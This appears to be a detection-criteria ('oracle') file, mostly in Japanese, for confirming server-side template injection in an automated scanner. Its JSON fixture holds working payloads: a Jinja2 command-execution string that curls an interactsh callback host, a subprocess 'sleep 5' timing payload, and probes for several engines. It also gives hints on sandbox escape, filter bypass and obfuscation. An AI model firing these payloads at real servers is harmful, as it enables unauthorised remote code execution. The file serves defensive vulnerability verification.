---
type: ssti
severity_cap: critical
description: Server-Side Template Injection の機械的判定基準
---

# SSTI Oracle

## 前提データ

```json
{
  "baseline": {
    "request": {"method": "POST", "url": "/preview", "body": {"template": "Hello World"}},
    "response": {"status": 200, "body": "Hello World", "timing_ms": 150}
  },
  "arithmetic_probe": {
    "payload_variants": [
      {"engine_hint": "jinja2", "payload": "{{7*7}}", "expected_render": "49"},
      {"engine_hint": "twig", "payload": "{{7*7}}", "expected_render": "49"},
      {"engine_hint": "freemarker", "payload": "${7*7}", "expected_render": "49"},
      {"engine_hint": "velocity", "payload": "#set($x=7*7)$x", "expected_render": "49"},
      {"engine_hint": "erb", "payload": "<%= 7*7 %>", "expected_render": "49"},
      {"engine_hint": "handlebars", "payload": "{{#with \"s\" as |string|}}{{#with \"constructor\"}}...49", "expected_render": "49"}
    ],
    "results": [
      {"engine_hint": "jinja2", "response": {"body": "Hello 49", "status": 200}}
    ]
  },
  "oob_probe": {
    "interactsh_session": "bbssti7a2.interactsh.com",
    "payload": "{{config.__class__.__init__.__globals__['os'].popen('curl bbssti7a2.interactsh.com').read()}}",
    "response": {"status": 200, "body": "Hello "},
    "callbacks_received": 1
  },
  "timing_probe": {
    "payload": "{{''.__class__.__mro__[1].__subclasses__()[356]('sleep 5',shell=True)}}",
    "response": {"timing_ms": 5200}
  }
}
```

## required_signals (OR: いずれか 1 つで confirmed)

### signal-a: arithmetic_evaluation
- **evaluator**: `body_grep`
- **criterion**:
  - arithmetic_probe の少なくとも 1 variant で `response.body contains "49"` AND `response.body does NOT contain "7*7"`
  - baseline.response.body には "49" が含まれないこと
- **false_positive_guards**:
  - ランダムな 2 つの掛け算 (`8*8=64`, `13*13=169`) でも同様に評価されること (hardcoded "49" ではない確認)
  - 少なくとも 2 variant で同一 engine の結果が一貫

### signal-b: oob_callback_from_template
- **evaluator**: `oob_callback`
- **criterion**:
  - `oob_probe.callbacks_received >= 1`
  - AND callback source_ip が target server に対応
  - AND 60 秒以内
- **false_positive_guards**:
  - baseline (普通のテキスト) では callback が届かない
  - interactsh session に canary token が含まれる

### signal-c: blind_timing_confirmation
- **evaluator**: `timing_delta`
- **criterion**: `timing_probe.timing_ms >= 4500` AND `baseline.timing_ms < 1000`
- **false_positive_guards**: 3 回実行して 3 回とも 4500ms 以上

## refutation_signals

### signal-r1: literal_output
- **evaluator**: `body_grep`
- **criterion**: response.body に `{{7*7}}` がそのまま含まれる (template が評価されず文字列として出力)

### signal-r2: escape_characters
- **evaluator**: `body_grep`
- **criterion**: response.body で `{`, `}` が `&#123;`, `&#125;` 等にエスケープされている

### signal-r3: syntax_error_rejected
- **evaluator**: `http_status`
- **criterion**: `status IN [400, 422]` AND body に `invalid template|syntax error` の message、かつ全ての variant で同じ挙動

## inconclusive_signals

### signal-i1: single_engine_only
- **criterion**: 1 つの engine variant のみでヒット (でも他は failed)
- **推奨 refine**: 同じ engine の advanced payload (sandbox escape, filter bypass)

### signal-i2: partial_render_with_encoding
- **criterion**: payload の一部が render されるが完全な arithmetic result にならない
- **推奨 refine**: payload を Unicode, base64, concat 等で obfuscate

### signal-i3: ssti_filtered_but_engine_present
- **criterion**: response headers に template engine 固有 (`X-Powered-By: Express + Pug`) があるが paylod は filter
- **推奨 refine**: engine 固有の delimiter 変種 (`#{...}` Pug, `{%...%}` Jinja2 control)

## PoC 生成ヒント

- 特定した engine を README に明記 (Jinja2 / Twig / FreeMarker / Velocity)
- 最小 payload (`{{7*7}}`) + OOB payload + RCE payload を段階的に提示
- confirmed レベル: arithmetic のみ = SSTI 確認、OOB = RCE、timing = blind RCE
